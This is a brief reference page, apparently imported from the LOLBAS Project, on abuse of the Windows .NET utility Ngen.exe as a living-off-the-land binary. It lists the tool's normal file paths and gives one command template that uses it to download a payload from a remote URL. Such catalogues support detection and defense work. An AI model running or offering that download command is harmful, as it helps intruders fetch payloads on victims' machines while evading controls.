---
title: "Ngen.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Ngen.exe

Microsoft Native Image Generator.

## How attackers use it
- **Download** (T1105): Downloads payload from remote server using the Microsoft Native Image Generator utility.
  `ngen.exe {REMOTEURL}`

## Normal locations
- `C:\Windows\Microsoft.NET\Framework\v2.0.50727\ngen.exe`
- `C:\Windows\Microsoft.NET\Framework64\v2.0.50727\ngen.exe`
- `C:\Windows\Microsoft.NET\Framework\v4.0.30319\ngen.exe`
- `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\ngen.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
